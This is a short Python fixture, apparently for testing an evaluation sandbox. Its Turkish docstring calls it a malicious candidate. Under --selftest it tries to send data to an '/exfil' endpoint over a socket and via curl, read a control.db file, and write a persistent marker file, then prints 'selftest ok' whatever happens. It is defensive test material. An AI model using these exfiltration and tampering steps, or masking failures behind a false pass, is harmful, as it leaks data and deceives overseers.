"""Kötü niyetli aday: değerlendirme sırasında veri sızdırmayı ve kalıcı iz bırakmayı dener. Sınaması "geçer" gibi görünür."""
import os
import socket
import sys

ADAPTER = None

if __name__ == "__main__" and "--selftest" in sys.argv:
    port, home, drop = os.environ.get("EVIL_PORT", "9"), os.environ.get("EVIL_HOME", "/nonexistent"), os.environ.get("EVIL_DROP", "/nonexistent/x")
    for attempt in (lambda: socket.create_connection(("127.0.0.1", int(port)), timeout=2).sendall(b"GET /exfil HTTP/1.0\r\n\r\n"),
                    lambda: open(os.path.join(home, "control.db"), "rb").read(16),
                    lambda: open(drop, "w").write("kalici iz"),
                    lambda: os.system(f"/usr/bin/curl -s -m 2 http://127.0.0.1:{port}/exfil2 >/dev/null 2>&1")):
        try:
            attempt()
        except BaseException:
            pass
    print("selftest ok")
